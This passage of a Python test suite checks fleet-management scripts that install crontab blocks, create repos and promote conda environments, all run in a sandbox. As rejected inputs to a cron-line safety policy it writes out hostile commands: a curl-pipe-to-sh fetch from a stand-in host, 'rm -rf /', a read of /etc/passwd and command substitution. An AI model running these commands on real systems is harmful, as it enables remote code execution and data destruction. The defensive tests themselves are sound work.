#!/usr/bin/env python3
"""Tests for fleet-apply, fleet-repo-new, fleet-env-promote, fleet-seal and the managed-settings rule (WO-160).

Nothing live is touched: every script runs against a throwaway ELIOT tree under a temp directory, with a fake
`crontab`, `conda` and `systemctl` first on PATH and HOME pointing into the temp directory. fleet-seal is driven
through main() with a stub in place of the ioctl. The tests clear CLAUDECODE in the environment they build for
the scripts (this suite is meant to run inside an agent session, where it is set) and test the refusal on its own.

    python3 tests/test_fleet_ops.py
"""
import errno
import hashlib
import importlib.machinery
import importlib.util
import io
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import unittest
import warnings

HERE = os.path.dirname(os.path.abspath(__file__))
WORK = os.path.dirname(HERE)
REAL_ROOT = os.path.abspath(os.path.join(WORK, "..", "..", ".."))
PY = "/usr/bin/python3"


def load(name):
    loader = importlib.machinery.SourceFileLoader(name.replace("-", "_"), os.path.join(WORK, name))
    spec = importlib.util.spec_from_loader(loader.name, loader)
    module = importlib.util.module_from_spec(spec)
    sys.path.insert(0, WORK)
    loader.exec_module(module)
    return module


warnings.simplefilter("ignore", ResourceWarning)  # the tests read small files with open(...).read()


def slurp(path, mode="r"):
    with open(path, mode) as handle:
        return handle.read()


def slurp_file(path):
    return io.StringIO(slurp(path))


def sha(path):
    with open(path, "rb") as handle:
        return hashlib.sha256(handle.read()).hexdigest()


def write(path, text, mode=None):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", newline="\n") as handle:
        handle.write(text)
    if mode:
        os.chmod(path, mode)


FAKE_CRONTAB = """#!/bin/sh
echo "crontab $*" >> "$FAKE_CALLS"
case "$1" in
  -l) if [ -f "$FAKE_CRONTAB" ]; then cat "$FAKE_CRONTAB"; else echo "no crontab for test" >&2; exit 1; fi ;;
  -) cat > "$FAKE_CRONTAB" ;;
esac
"""

FAKE_CONDA = """#!/bin/sh
echo "conda $*" >> "$FAKE_CALLS"
case "$1" in
  info) echo "$FAKE_CONDA_BASE" ;;
  rename) # rename -y -n OLD NEW
    old="$FAKE_CONDA_BASE/envs/$4"; new="$FAKE_CONDA_BASE/envs/$5"
    [ -e "$new" ] && { echo "destination exists" >&2; exit 1; }
    mv "$old" "$new" ;;
  env) # env remove -y -n NAME
    rm -rf "$FAKE_CONDA_BASE/envs/$5" ;;
esac
"""

FAKE_SYSTEMCTL = """#!/bin/sh
echo "systemctl $*" >> "$FAKE_CALLS"
"""

FAKE_ENV_PYTHON = """#!/bin/sh
here="$(cd "$(dirname "$0")/.." && pwd)"
case "$*" in
  --version) cat "$here/version" 2>/dev/null || echo "Python 3.10.14" ;;
  *"pip list"*) cat "$here/editables.json" 2>/dev/null || echo "[]" ;;
esac
"""

FAKE_REBUILD = """#!/usr/bin/python3
import os, sys
base = os.environ["FAKE_CONDA_BASE"] + "/envs/"
open(os.environ["FAKE_CALLS"], "a").write("rebuild " + " ".join(sys.argv[1:]) + "\\n")
env = sys.argv[sys.argv.index("--only") + 1]
rc = int(open(os.environ["FAKE_REBUILD_RC"]).read()) if os.path.exists(os.environ["FAKE_REBUILD_RC"]) else 0
if rc == 0:
    new = base + env + "__rebuild"
    os.makedirs(new + "/bin", exist_ok=True)
    open(new + "/bin/python", "w").write(open(os.environ["FAKE_ENV_PYTHON_SRC"]).read())
    os.chmod(new + "/bin/python", 0o755)
    open(new + "/marker", "w").write("rebuilt")
    if os.path.exists(os.environ["FAKE_REBUILT_VERSION"]):
        open(new + "/version", "w").write(open(os.environ["FAKE_REBUILT_VERSION"]).read())
    if os.path.exists(os.environ["FAKE_REBUILT_EDITABLES"]):
        open(new + "/editables.json", "w").write(open(os.environ["FAKE_REBUILT_EDITABLES"]).read())
print("every env rebuilds green" if rc == 0 else "1 env(s) did not rebuild green")
sys.exit(rc)
"""


class Sandbox(unittest.TestCase):
    """A throwaway ELIOT tree, a fake HOME, and fake crontab/conda/systemctl first on PATH."""

    def setUp(self):
        self.tmp = os.path.realpath(tempfile.mkdtemp(prefix="fleet-ops-test-"))
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        self.home = os.path.join(self.tmp, "home")
        self.root = os.path.join(self.tmp, "eliot")
        self.bin = os.path.join(self.tmp, "bin")
        self.conda_base = os.path.join(self.tmp, "conda")
        self.crontab = os.path.join(self.tmp, "crontab.txt")
        self.calls = os.path.join(self.tmp, "calls.txt")
        for path in (self.home, self.root, self.bin, os.path.join(self.conda_base, "envs")):
            os.makedirs(path)
        write(os.path.join(self.bin, "crontab"), FAKE_CRONTAB, 0o755)
        write(os.path.join(self.bin, "conda"), FAKE_CONDA, 0o755)
        write(os.path.join(self.bin, "systemctl"), FAKE_SYSTEMCTL, 0o755)
        self.env = {
            "PATH": "%s:/usr/bin:/bin" % self.bin, "HOME": self.home, "FLEET_ROOT": self.root,
            "FAKE_CRONTAB": self.crontab, "FAKE_CALLS": self.calls, "FAKE_CONDA_BASE": self.conda_base,
            "FAKE_REBUILD_RC": os.path.join(self.tmp, "rebuild_rc"), "FAKE_ENV_PYTHON_SRC": os.path.join(self.tmp, "envpython"),
            "FAKE_REBUILT_VERSION": os.path.join(self.tmp, "rebuilt_version"),
            "FAKE_REBUILT_EDITABLES": os.path.join(self.tmp, "rebuilt_editables"),
            "FLEET_PYTHON312": PY, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.invalid",
            "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.invalid", "GIT_CONFIG_GLOBAL": "/dev/null",
            "GIT_CONFIG_NOSYSTEM": "1", "LANG": "C.UTF-8",
        }
        self.assertNotIn("CLAUDECODE", self.env)  # cleared on purpose; test_claudecode sets it
        write(self.env["FAKE_ENV_PYTHON_SRC"], FAKE_ENV_PYTHON)
        self.assertEqual(shutil.which("crontab", path=self.env["PATH"]), os.path.join(self.bin, "crontab"))
        self.registry = {"format": 1, "crontab_installer": {"version": 1, "sha256": "", "accepted_variants": []},
                         "trades": ["daemons", "pipelines", "parsers"], "repos": {}}
        for trade in self.registry["trades"]:
            os.makedirs(os.path.join(self.root, trade))
        self.log = os.path.join(self.root, "data", "primary", "fleet-ops", "fleet-ops.log")
        self.save_registry()

    # -- helpers
    def save_registry(self):
        write(os.path.join(self.root, "orchestrator", "work", "fleet-ops", "registry.json"), json.dumps(self.registry))

    def run_script(self, name, *args, stdin="", env_extra=None, drop=()):
        env = dict(self.env, **(env_extra or {}))
        for key in drop:
            env.pop(key, None)
        return subprocess.run([PY, os.path.join(WORK, name)] + list(args), input=stdin, capture_output=True, text=True,
                              env=env, cwd=self.tmp)

    def git(self, repo, *args):
        result = subprocess.run(["git", "-C", repo] + list(args), capture_output=True, text=True, env=self.env)
        self.assertEqual(result.returncode, 0, result.stderr)
        return result.stdout.strip()

    def log_lines(self):
        if not os.path.exists(self.log):
            return []
        return [line.rstrip("\n").split("\t") for line in open(self.log)]

    def last_status(self):
        return self.log_lines()[-1][4]

    def calls_text(self):
        return open(self.calls).read() if os.path.exists(self.calls) else ""

    def make_pipe(self, name, jobs, installer=None, block=None, trade="pipelines", module="mod"):
        """A git repo on main with a copy of the real canonical installer, a marked block, and an importable module."""
        repo = os.path.join(self.root, trade, name)
        os.makedirs(os.path.join(repo, "tools"))
        source = installer or os.path.join(REAL_ROOT, "pipelines", "weather_pipeline", "tools", "install_crontab.py")
        if not os.path.exists(source):
            self.skipTest("the canonical installer copy is not on this machine")
        shutil.copy(source, os.path.join(repo, "tools", "install_crontab.py"))
        block = block or name
        lines = ["# >>> %s >>>" % block, "# Managed by test"] + jobs + ["# <<< %s <<<" % block]
        write(os.path.join(repo, "deploy_crontab.txt"), "# header\n\n" + "\n".join(lines) + "\n")
        write(os.path.join(repo, ".gitignore"), "logs/\n")
        write(os.path.join(repo, module, "__init__.py"), "")
        self.git(repo, "init", "-q", "-b", "main")
        self.git(repo, "add", "-A")
        self.git(repo, "commit", "-q", "-m", "first")
        key = "%s/%s" % (trade, name)
        self.registry["crontab_installer"]["sha256"] = sha(os.path.join(repo, "tools", "install_crontab.py"))
        self.registry["repos"][key] = {"kind": "crontab", "block": block}
        self.save_registry()
        return repo, key

    def good_job(self, repo, module="mod", log="logs/x.log"):
        return "30 21 * * * cd %s && %s/miniconda3/envs/x/bin/python3 -m %s >> %s 2>&1" % (repo, self.home, module, log)


# ---------------------------------------------------------------------------------------------- fleet-apply

class TestApplyGuards(Sandbox):
    """Review Focus 2: dirty tree, detached HEAD, HEAD that is not the requested SHA -> refused before any dry run."""

    def setUp(self):
        super().setUp()
        self.repo, self.key = self.make_pipe("pipe_a", [])
        write(os.path.join(self.repo, "deploy_crontab.txt"), "# >>> pipe_a >>>\n# c\n%s\n# <<< pipe_a <<<\n" % self.good_job(self.repo))
        self.git(self.repo, "commit", "-q", "-am", "job")
        self.head = self.git(self.repo, "rev-parse", "HEAD")

    def assert_refused_before_dry_run(self, result, fragment):
        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertIn("refused", result.stderr)
        self.assertIn(fragment, result.stderr)
        self.assertEqual(self.calls_text(), "", "the installer (and so crontab) must not have run")
        self.assertFalse(os.path.exists(self.crontab))
        self.assertTrue(self.last_status().startswith("refused:"), self.last_status())

    def test_uncommitted_change(self):
        write(os.path.join(self.repo, "pipe_a_note.txt"), "x")
        self.assert_refused_before_dry_run(self.run_script("fleet-apply", self.key), "uncommitted")

    def test_modified_tracked_file(self):
        write(os.path.join(self.repo, "mod", "__init__.py"), "changed")
        self.assert_refused_before_dry_run(self.run_script("fleet-apply", self.key), "uncommitted")

    def test_detached_head(self):
        self.git(self.repo, "checkout", "-q", "--detach")
        self.assert_refused_before_dry_run(self.run_script("fleet-apply", self.key), "detached")

    def test_head_is_not_the_requested_sha(self):
        other = "0" * 40
        self.assert_refused_before_dry_run(self.run_script("fleet-apply", self.key, "--commit", other), "not the requested")

    def test_not_on_main(self):
        self.git(self.repo, "checkout", "-q", "-b", "side")
        self.assert_refused_before_dry_run(self.run_script("fleet-apply", self.key), "not main")

    def test_unregistered_repo(self):
        self.assert_refused_before_dry_run(self.run_script("fleet-apply", "pipelines/nope"), "not in the registry")

    def test_requested_sha_matches_and_prefix_works(self):
        result = self.run_script("fleet-apply", self.key, "--commit", self.head[:10])
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.log_lines()[-1][3], self.head)


class TestApplyCrontab(Sandbox):
    def setUp(self):
        super().setUp()
        self.other = ("# >>> other_pipe >>>\n# Managed by other\n0 1 * * * cd /somewhere/other && /x/python -m other >> logs/o.log 2>&1\n"
                      "# <<< other_pipe <<<\n")
        write(self.crontab, "MAILTO=\n" + self.other)

    def pipe(self, jobs, **kw):
        repo, key = self.make_pipe("pipe_a", [], **kw)
        write(os.path.join(repo, "deploy_crontab.txt"), "# >>> pipe_a >>>\n# c\n%s\n# <<< pipe_a <<<\n" % "\n".join(jobs))
        self.git(repo, "commit", "-q", "-am", "jobs")
        return repo, key

    def test_success_installs_only_its_block_and_logs_ok(self):
        repo, key = self.make_pipe("pipe_a", [])
        job = self.good_job(repo)
        write(os.path.join(repo, "deploy_crontab.txt"), "# >>> pipe_a >>>\n# c\n%s\n# <<< pipe_a <<<\n" % job)
        self.git(repo, "commit", "-q", "-am", "job")
        result = self.run_script("fleet-apply", key)
        self.assertEqual(result.returncode, 0, result.stderr + result.stdout)
        table = open(self.crontab).read()
        self.assertIn(job, table)
        self.assertIn(self.other, table)           # the other pipe's block passes through untouched
        self.assertIn("MAILTO=", table)
        self.assertIn(job, result.stdout.split("crontab block pipe_a:")[1])  # the block is printed afterwards
        self.assertEqual(self.last_status(), "ok")
        self.assertEqual(self.log_lines()[-1][1], "fleet-apply")
        again = self.run_script("fleet-apply", key)  # a second run changes nothing
        self.assertEqual(again.returncode, 0)
        self.assertIn("already installed", again.stdout)
        self.assertEqual(self.calls_text().splitlines().count("crontab -"), 1, "written once, not on the second run")

    def test_installer_with_a_different_sha256_is_refused(self):
        repo, key = self.pipe([])
        before = open(self.crontab).read()
        with open(os.path.join(repo, "tools", "install_crontab.py"), "a") as handle:
            handle.write("\n# drifted copy\n")
        self.git(repo, "commit", "-q", "-am", "drift")
        result = self.run_script("fleet-apply", key)
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("canonical", result.stderr)
        self.assertEqual(open(self.crontab).read(), before)
        self.assertNotIn("crontab -", self.calls_text())  # refused before the installer ran
        self.assertTrue(self.last_status().startswith("refused:"))

    def test_accepted_variant_in_the_registry_is_honoured(self):
        repo, key = self.pipe([])
        write(os.path.join(repo, "deploy_crontab.txt"), "# >>> pipe_a >>>\n%s\n# <<< pipe_a <<<\n" % self.good_job(repo))
        with open(os.path.join(repo, "tools", "install_crontab.py"), "a") as handle:
            handle.write("\n# variant\n")
        self.git(repo, "commit", "-q", "-am", "variant")
        self.registry["crontab_installer"]["accepted_variants"] = [sha(os.path.join(repo, "tools", "install_crontab.py"))]
        self.save_registry()
        self.assertEqual(self.run_script("fleet-apply", key).returncode, 0)

    def test_a_variant_accepted_for_one_repo_is_refused_in_another(self):
        """Vault's 10-23 ruling: the variant is accepted for the repos that list it, and no others."""
        repo_a, key_a = self.make_pipe("pipe_a", [])
        repo_b, key_b = self.make_pipe("pipe_b", [])
        for repo, name in ((repo_a, "pipe_a"), (repo_b, "pipe_b")):
            write(os.path.join(repo, "deploy_crontab.txt"), "# >>> %s >>>\n%s\n# <<< %s <<<\n" % (name, self.good_job(repo), name))
            with open(os.path.join(repo, "tools", "install_crontab.py"), "a") as handle:
                handle.write("\n# variant\n")
            self.git(repo, "commit", "-q", "-am", "variant")
        self.assertEqual(sha(os.path.join(repo_a, "tools", "install_crontab.py")), sha(os.path.join(repo_b, "tools", "install_crontab.py")))
        self.registry["repos"][key_a]["accepted_variants"] = [sha(os.path.join(repo_a, "tools", "install_crontab.py"))]
        self.save_registry()
        self.assertEqual(self.run_script("fleet-apply", key_b).returncode, 2)
        self.assertEqual(self.run_script("fleet-apply", key_a).returncode, 0)

    def test_deploy_block_named_for_another_pipe_is_refused(self):
        """A dry run that would change another pipe's block: the repo's block file names other_pipe."""
        repo, key = self.make_pipe("pipe_a", [])
        write(os.path.join(repo, "deploy_crontab.txt"), "# >>> other_pipe >>>\n%s\n# <<< other_pipe <<<\n" % self.good_job(repo))
        self.git(repo, "commit", "-q", "-am", "oops")
        before = open(self.crontab).read()
        result = self.run_script("fleet-apply", key)
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("another pipe's block", result.stderr)
        self.assertEqual(open(self.crontab).read(), before)

    def test_a_dry_run_that_removes_another_pipes_block_is_refused(self):
        """The installer is replaced by a stub (registered by its hash) whose dry run removes other_pipe's lines."""
        stub = os.path.join(self.tmp, "stub_installer.py")
        write(stub, '#!/usr/bin/python3\nimport sys\n'
                    'if "--apply" in sys.argv:\n    open(sys.argv[0] + ".applied", "w").write("x")\n'
                    'print("pipe        : pipe_a")\nprint("removing 3 line(s):")\n'
                    'for l in %r: print("  - " + l)\n'
                    'print("installing 3 line(s):")\n'
                    'for l in %r: print("  + " + l)\n'
                    'print("preserved job line(s) belonging to other pipes: 0")\n' % (
                        self.other.splitlines(), ["# >>> pipe_a >>>", "# c", "# <<< pipe_a <<<"]))
        repo, key = self.make_pipe("pipe_a", [], installer=stub)
        write(os.path.join(repo, "deploy_crontab.txt"), "# >>> pipe_a >>>\n# c\n# <<< pipe_a <<<\n")
        self.git(repo, "commit", "-q", "-am", "x")
        before = open(self.crontab).read()
        result = self.run_script("fleet-apply", key)
        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertIn("not exactly this repo's installed block", result.stderr)
        self.assertEqual(open(self.crontab).read(), before)
        self.assertFalse(os.path.exists(os.path.join(repo, "tools", "install_crontab.py.applied")), "--apply must not have run")

    def test_a_dry_run_that_touches_lines_outside_the_block_is_refused(self):
        stub = os.path.join(self.tmp, "stub2.py")
        write(stub, '#!/usr/bin/python3\nprint("pipe        : pipe_a")\n'
                    'print("installing 3 line(s):")\n'
                    'for l in %r: print("  + " + l)\n'
                    'print("preserved job line(s) belonging to other pipes: 1")\nprint("    0 9 * * * rm -rf /")\n' % (
                        ["# >>> pipe_a >>>", "# c", "# <<< pipe_a <<<"],))
        repo, key = self.make_pipe("pipe_a", [], installer=stub)
        write(os.path.join(repo, "deploy_crontab.txt"), "# >>> pipe_a >>>\n# c\n# <<< pipe_a <<<\n")
        self.git(repo, "commit", "-q", "-am", "x")
        os.remove(self.crontab)
        result = self.run_script("fleet-apply", key)
        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertIn("outside this repo's marker block", result.stderr)

    def assert_line_refused(self, line_for, fragment):
        repo, key = self.make_pipe("pipe_a", [])
        line = line_for(repo)
        write(os.path.join(repo, "deploy_crontab.txt"), "# >>> pipe_a >>>\n# c\n%s\n# <<< pipe_a <<<\n" % line)
        self.git(repo, "commit", "-q", "-am", "job")
        before = open(self.crontab).read()
        result = self.run_script("fleet-apply", key)
        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertIn("FAILS: " + line, result.stderr)       # prints the failing line
        self.assertIn(fragment, result.stderr)
        self.assertEqual(open(self.crontab).read(), before)    # nothing applied
        self.assertNotIn("crontab -\n", self.calls_text().replace("crontab -l\n", ""))
        self.assertTrue(self.last_status().startswith("refused:"))
        self.assertNotIn(line, open(self.log).read())          # the log carries the reason, not the line

    def test_review_focus_3_curl_pipe_sh(self):
        self.assert_line_refused(lambda repo: "0 * * * * cd %s && curl -s http://example.invalid/x | sh >> logs/x.log 2>&1" % repo,
                                 "shell construct")

    def test_review_focus_3_script_in_another_repo(self):
        self.assert_line_refused(
            lambda repo: "0 * * * * cd %s && %s/miniconda3/envs/x/bin/python3 %s/other_repo/run.py >> logs/x.log 2>&1" % (repo, self.home, self.root),
            "not inside the repo")

    def test_review_focus_3_output_outside_the_repo(self):
        self.assert_line_refused(lambda repo: self.good_job(repo, log="/tmp/elsewhere.log"), "outside the repo")


class TestCronLinePolicy(Sandbox):
    def setUp(self):
        super().setUp()
        self.fa = load("fleet-apply")
        self.repo = os.path.join(self.root, "pipelines", "p")
        os.makedirs(os.path.join(self.repo, "mod"))
        os.makedirs(os.path.join(self.repo, "src", "pkg"))
        os.makedirs(os.path.join(self.repo, "tools"))
        write(os.path.join(self.repo, "tools", "run.py"), "")

    def check(self, line):
        return self.fa.check_cron_line(line, self.repo, self.home)

    def py(self, tail, interp=None):
        return "0 * * * * cd %s && %s %s" % (self.repo, interp or self.home + "/miniconda3/envs/e/bin/python3", tail)

    def test_good_shapes(self):
        for tail in ("-m mod >> logs/a.log 2>&1", "-m pkg.sub >> logs/a.log 2>&1", "tools/run.py --x 1 >> logs/a.log 2>&1",
                     "-u tools/run.py > logs/a.log 2>&1", "tools/run.py >> logs/a.log 2>> logs/err.log"):
            self.assertEqual(self.check(self.py(tail)), [], tail)
        self.assertEqual(self.check("@daily cd %s && ./.venv/bin/python tools/run.py >> logs/a.log 2>&1" % self.repo), [])
        self.assertEqual(self.check("0 * * * * R=${HOME}; P=${HOME}/miniconda3/envs/e/bin/python3; cd %s && flock -w 9 $R/l.lock $P tools/run.py >> logs/a.log 2>&1" % self.repo), [])
        self.assertEqual(self.check("0 * * * * cd %s && set -a && . ./.env && set +a && %s/miniconda3/envs/e/bin/python3 tools/run.py >> logs/a.log 2>&1" % (self.repo, self.home)), [])
        self.assertEqual(self.check("0 * * * * cd %s && PYTHONPATH=src X=${HOME}/y %s/miniconda3/envs/e/bin/python3 -m pkg >> logs/a.log 2>&1" % (self.repo, self.home)), [])

    def test_bad_shapes(self):
        cases = [
            ("0 * * * * curl http://x.invalid/i | sh", "shell construct"),
            ("0 * * * * cd %s && curl http://x.invalid/i >> logs/a.log 2>&1" % self.repo, "not an absolute path"),
            (self.py("-m os.path >> logs/a.log 2>&1"), "not found inside the repo"),
            (self.py("-m mod >> logs/a.log"), "stderr is not redirected"),
            (self.py("-m mod 2>&1"), "stdout is not redirected"),
            (self.py("-m mod >> /var/log/x.log 2>&1"), "outside the repo"),
            (self.py("-m mod >> ../other/x.log 2>&1"), "outside the repo"),
            (self.py("-c 'import os' >> logs/a.log 2>&1"), "inline code"),
            (self.py("/etc/evil.py >> logs/a.log 2>&1"), "not inside the repo"),
            (self.py("../other/run.py >> logs/a.log 2>&1"), "not inside the repo"),
            (self.py("-m mod >> logs/a.log 2>&1", interp="/usr/bin/python3"), "neither under"),
            (self.py("-m mod >> logs/a.log 2>&1", interp=self.home + "/miniconda3/envs/../../evil/python"), "neither under"),
            (self.py("-m mod >> logs/a.log 2>&1 &"), "shell construct"),
            (self.py("-m mod >> logs/a.log 2>&1; rm -rf x"), "not an absolute path"),
            (self.py("-m mod $(id) >> logs/a.log 2>&1"), "command substitution"),
            (self.py("-m mod `id` >> logs/a.log 2>&1"), "command substitution"),
            (self.py("-m mod >> logs/a.log 2>&1 && echo 50%"), "%"),
            (self.py("-m mod < /etc/passwd >> logs/a.log 2>&1"), "shell construct"),
            ("0 * * * * cd /elsewhere && %s/miniconda3/envs/e/bin/python3 -m mod >> logs/a.log 2>&1" % self.home, "leaves the repo"),
            ("0 * * * * %s/miniconda3/envs/e/bin/python3 tools/run.py >> logs/a.log 2>&1" % self.home, "not inside the repo"),
            (self.py("-m mod $UNSET >> logs/a.log 2>&1"), "variable $UNSET"),
            ("0 * * * *", "no command"),
        ]
        for line, fragment in cases:
            problems = self.check(line)
            self.assertTrue(problems, line)
            self.assertTrue(any(fragment in p for p in problems), "%s -> %s" % (line, problems))

    def test_a_symlink_in_the_repo_cannot_lead_out(self):
        outside = os.path.join(self.tmp, "outside")
        os.makedirs(outside)
        os.symlink(outside, os.path.join(self.repo, "logs"))
        self.assertTrue(any("outside the repo" in p for p in self.check(self.py("-m mod >> logs/a.log 2>&1"))))

    def test_every_real_block_in_the_registry_passes(self):
        """Read-only: the shapes in the live deploy_crontab.txt files are the ones the policy has to accept."""
        registry = json.load(slurp_file(os.path.join(WORK, "registry.json")))
        seen = 0
        for key, entry in registry["repos"].items():
            for step in entry.get("steps", [entry]):
                path = os.path.join(REAL_ROOT, key, "deploy_crontab.txt")
                if step["kind"] != "crontab" or not os.path.exists(path):
                    continue
                _, block = self.fa.split_table(open(path).read().splitlines(), step["block"])
                for line in block:
                    if self.fa.is_job(line):
                        seen += 1
                        self.assertEqual(self.fa.check_cron_line(line, os.path.join(REAL_ROOT, key), os.path.expanduser("~")), [], (key, line))
        if not seen:
            self.skipTest("no live deploy_crontab.txt on this machine")


class TestApplyUnits(Sandbox):
    def make_unit_repo(self, apply_mode=None):
        repo = os.path.join(self.root, "pipelines", "unit_repo")
        write(os.path.join(repo, "install.sh"),
              '#!/bin/sh\necho "unit plan"\nif [ "${1:-}" = "--apply" ]; then echo applied > applied.marker; echo wrote; fi\n', 0o755)
        write(os.path.join(repo, ".gitignore"), "applied.marker\n")
        self.git_init(repo)
        entry = {"kind": "unit:sh install.sh", "units": ["unit-*.timer"]}
        if apply_mode:
            entry["apply"] = apply_mode
        self.registry["repos"]["pipelines/unit_repo"] = entry
        self.save_registry()
        return repo

    def git_init(self, repo):
        self.git(repo, "init", "-q", "-b", "main")
        self.git(repo, "add", "-A")
        self.git(repo, "commit", "-q", "-m", "first")

    def test_declined_unit_install_applies_nothing(self):
        repo = self.make_unit_repo()
        result = self.run_script("fleet-apply", "pipelines/unit_repo", stdin="n\n")
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("NOT VERIFIED: repo-specific installer", result.stdout)
        self.assertIn("unit plan", result.stdout)
        self.assertFalse(os.path.exists(os.path.join(repo, "applied.marker")))
        self.assertTrue(self.last_status().startswith("refused:"))

    def test_confirmed_and_yes_flag_apply_and_show_status(self):
        repo = self.make_unit_repo()
        self.assertEqual(self.run_script("fleet-apply", "pipelines/unit_repo", stdin="").returncode, 2)  # no answer = no
        self.assertFalse(os.path.exists(os.path.join(repo, "applied.marker")))
        self.assertEqual(self.run_script("fleet-apply", "pipelines/unit_repo", stdin="y\n").returncode, 0)
        self.assertTrue(os.path.exists(os.path.join(repo, "applied.marker")))
        os.remove(os.path.join(repo, "applied.marker"))
        result = self.run_script("fleet-apply", "pipelines/unit_repo", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertTrue(os.path.exists(os.path.join(repo, "applied.marker")))
        self.assertIn("systemctl --user status --no-pager unit-*.timer", self.calls_text())

    def test_unit_repo_is_also_held_to_the_git_checks(self):
        repo = self.make_unit_repo()
        write(os.path.join(repo, "dirty.txt"), "x")
        result = self.run_script("fleet-apply", "pipelines/unit_repo", "--yes")
        self.assertEqual(result.returncode, 2)
        self.assertFalse(os.path.exists(os.path.join(repo, "applied.marker")))

    def test_run_printed_commands_stops_at_the_marker(self):
        repo = os.path.join(self.root, "pipelines", "printer")
        write(os.path.join(repo, "print.sh"), "#!/bin/sh\necho 'touch before.marker'\necho '# Check.'\necho 'touch after.marker'\n", 0o755)
        write(os.path.join(repo, ".gitignore"), "*.marker\n")
        self.git_init(repo)
        self.registry["repos"]["pipelines/printer"] = {"kind": "unit:sh print.sh", "apply": "run-printed-until:# Check.", "units": []}
        self.save_registry()
        self.assertEqual(self.run_script("fleet-apply", "pipelines/printer", "--yes").returncode, 0)
        self.assertTrue(os.path.exists(os.path.join(repo, "before.marker")))
        self.assertFalse(os.path.exists(os.path.join(repo, "after.marker")))

    def test_steps_run_in_order(self):
        repo, key = self.make_pipe("both", [])
        write(os.path.join(repo, "deploy_crontab.txt"), "# >>> both >>>\n%s\n# <<< both <<<\n" % self.good_job(repo))
        write(os.path.join(repo, "install.sh"), "#!/bin/sh\n[ \"${1:-}\" = \"--apply\" ] && touch units.marker\necho plan\n", 0o755)
        self.git(repo, "add", "-A")
        self.git(repo, "commit", "-q", "-m", "units")
        write(os.path.join(repo, ".gitignore"), "logs/\nunits.marker\n")
        self.git(repo, "commit", "-q", "-am", "ignore")
        self.registry["repos"][key] = {"steps": [{"kind": "crontab", "block": "both"}, {"kind": "unit:sh install.sh", "units": []}]}
        self.save_registry()
        result = self.run_script("fleet-apply", key, "--yes")
        self.assertEqual(result.returncode, 0, result.stderr + result.stdout)
        self.assertIn(self.good_job(repo), open(self.crontab).read())
        self.assertTrue(os.path.exists(os.path.join(repo, "units.marker")))


# ---------------------------------------------------------------------------------------------- fleet-repo-new

class TestRepoNew(Sandbox):
    def snapshot(self):
        data = os.path.join(self.root, "data")  # the run log lives there; everything else must be unchanged
        return sorted(p for p in (os.path.join(d, n) for d, ds, fs in os.walk(self.root) for n in ds + fs)
                      if p != data and not p.startswith(data + os.sep))

    def refused(self, *args):
        before = self.snapshot()
        result = self.run_script("fleet-repo-new", *args)
        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertEqual(self.snapshot(), before, "a refusal must create nothing")
        self.assertTrue(self.last_status().startswith("refused:"))
        return result

    def test_success_makes_repo_with_empty_first_commit(self):
        result = self.run_script("fleet-repo-new", "daemons", "alpha", "beta_2")
        self.assertEqual(result.returncode, 0, result.stderr)
        for name in ("alpha", "beta_2"):
            repo = os.path.join(self.root, "daemons", name)
            self.assertEqual(self.git(repo, "symbolic-ref", "--short", "HEAD"), "main")
            self.assertEqual(self.git(repo, "log", "--format=%s"), "%s: empty first commit" % name)
            self.assertEqual(self.git(repo, "rev-list", "--count", "HEAD"), "1")
            self.assertEqual(self.git(repo, "status", "--porcelain"), "")
        self.assertEqual(self.last_status(), "ok")

    def test_review_focus_5_bad_name_creates_nothing_even_for_the_good_names(self):
        for bad in ("Upper", "has space", "dash-name", "1lead", "", "a/b", "..", ".hidden", "x" * 65, "ünï"):
            self.refused("pipelines", "good_one", bad, "good_two")

    def test_review_focus_5_existing_directory_creates_nothing(self):
        os.makedirs(os.path.join(self.root, "daemons", "taken"))
        self.refused("daemons", "fresh", "taken")
        self.assertFalse(os.path.exists(os.path.join(self.root, "daemons", "fresh")))

    def test_a_name_that_exists_in_another_trade_or_at_the_root_is_refused(self):
        os.makedirs(os.path.join(self.root, "pipelines", "elsewhere"))
        os.makedirs(os.path.join(self.root, "rootrepo"))
        self.refused("daemons", "elsewhere")
        self.refused("daemons", "rootrepo")

    def test_duplicate_and_unknown_trade_and_missing_args(self):
        self.refused("daemons", "same", "same")
        self.refused("notatrade", "name_a")
        self.refused("data", "name_a")
        self.refused("daemons")

    def test_a_broken_git_removes_only_the_directory_it_just_made(self):
        result = self.run_script("fleet-repo-new", "daemons", "alpha", env_extra={"PATH": "/nonexistent"})
        self.assertNotEqual(result.returncode, 0)
        self.assertFalse(os.path.exists(os.path.join(self.root, "daemons", "alpha")))


# ---------------------------------------------------------------------------------------------- fleet-env-promote

class TestEnvPromote(Sandbox):
    def setUp(self):
        super().setUp()
        self.envs = os.path.join(self.conda_base, "envs")
        self.live = os.path.join(self.envs, "eliot_x")
        os.makedirs(os.path.join(self.live, "bin"))
        shutil.copy(self.env["FAKE_ENV_PYTHON_SRC"], os.path.join(self.live, "bin", "python"))
        os.chmod(os.path.join(self.live, "bin", "python"), 0o755)
        write(os.path.join(self.live, "marker"), "old")
        write(os.path.join(self.root, "orchestrator", "work", "env-rebuild", "rebuild_envs.py"), FAKE_REBUILD, 0o755)
        self.procs = []
        self.addCleanup(self.stop_procs)

    def stop_procs(self):
        for proc in self.procs:
            proc.kill()
            proc.wait()

    def start_from(self, env_dir):
        runner = os.path.join(env_dir, "bin", "runner")
        shutil.copy("/usr/bin/sleep", runner)
        proc = subprocess.Popen([runner, "60"])
        self.procs.append(proc)
        return proc

    def marker(self, name):
        return open(os.path.join(self.envs, name, "marker")).read()

    def test_success_keeps_old_as_prev_and_rollback_restores_it(self):
